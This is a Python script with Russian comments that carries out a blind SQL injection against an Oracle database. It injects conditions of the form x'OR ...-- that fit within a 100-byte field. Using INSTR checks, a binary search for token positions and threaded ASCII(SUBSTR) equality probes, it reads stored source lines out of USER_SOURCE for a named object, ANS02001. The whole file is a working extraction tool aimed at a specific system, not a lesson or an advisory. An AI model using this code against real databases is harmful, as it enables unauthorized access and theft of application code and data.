"""Семантическое чтение строки исходника: токены и знаки по позициям.

Адрес строки объекта: (SELECT TEXT FROM USER_SOURCE WHERE NAME='ANS02001'
AND LINE=520) — 64 знака. Над ним помещаются условия с INSTR (проверка
«есть ли в строке такой фрагмент») и с ASCII(SUBSTR(...)) (знак в позиции,
равенством).

Полное посимвольное чтение через BETWEEN не помещается в лимит поля
(адрес 64 + 31 = 95 знаков условия при 92 доступных), поэтому знак
определяется равенством по списку правдоподобных символов: для SQL это
несколько проб на знак.

    python3 src_probe.py tokens ANS02001 520 SELECT FROM REESTRFL_RN
    python3 src_probe.py chars  ANS02001 520 52
"""
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from fast import truth  # noqa: E402

PREFIX = "x'OR "
SUFFIX = "--"
LIMIT = 100

# Знаки, встречающиеся в SQL: сначала буквы и пробел, потом знаки.
CANDIDATES = (
    [32, 95] +
    list(range(65, 91)) + list(range(97, 123)) +
    list(range(48, 58)) +
    [40, 41, 44, 46, 39, 58, 59, 61, 43, 45, 42, 47, 37, 60, 62, 33, 35, 38, 94, 124, 10, 9]
)


def payload_len(cond):
    return len(PREFIX + cond + SUFFIX)


def check(cond):
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается в лимит поля (%d B): %s' % (payload_len(cond), cond))
    return truth(cond, anchored=False)


def addr(name, line):
    return "(SELECT TEXT FROM USER_SOURCE WHERE NAME='%s' AND LINE=%d)" % (name, line)


def has_token(base, token):
    """Есть ли фрагмент в строке?"""
    cond = "INSTR(%s,'%s')!=0" % (base, token)
    if payload_len(cond) > LIMIT:
        raise ValueError('условие не помещается (%d B)' % payload_len(cond))
    return check(cond)


def token_position(base, token):
    """Позиция фрагмента в строке: INSTR(...) BETWEEN 1 AND n — монотонно."""
    lo, hi = 1, 200
    while lo < hi:
        mid = (lo + hi) // 2
        cond = "INSTR(%s,'%s') BETWEEN 1 AND %d" % (base, token, mid)
        if payload_len(cond) > LIMIT:
            hi = mid - 1
            continue
        if check(cond):
            hi = mid
        else:
            lo = mid + 1
    return lo if lo <= 200 else None


def char_at(base, pos):
    """Знак в позиции: равенство по списку правдоподобных символов."""
    def one(code):
        cond = "ASCII(SUBSTR(%s,%d,1))=%d" % (base, pos, code)
        if payload_len(cond) > LIMIT:
            return code, False
        return code, check(cond)

    with ThreadPoolExecutor(max_workers=8) as pool:
        for code, ok in pool.map(one, CANDIDATES):
            if ok:
                return chr(code)
    return None


def probe_tokens(name, line, tokens):
    base = addr(name, line)
    out = {}
    for token in tokens:
        try:
            out[token] = has_token(base, token)
        except Exception as exc:  # noqa: BLE001
            out[token] = 'ошибка: %s' % str(exc)[:50]
    return out


def main():
    mode = sys.argv[1]
    name = sys.argv[2]
    line = int(sys.argv[3])
    if mode == 'tokens':
        result = probe_tokens(name, line, sys.argv[4:])
        for token, ok in result.items():
            print('%-16s %s' % (token, ok))
    elif mode == 'pos':
        base = addr(name, line)
        for token in sys.argv[4:]:
            print('%-16s позиция %s' % (token, token_position(base, token)))
    elif mode == 'chars':
        base = addr(name, line)
        positions = [int(x) for x in sys.argv[4:]]
        for pos in positions:
            print('позиция %d -> %r' % (pos, char_at(base, pos)))


if __name__ == '__main__':
    main()
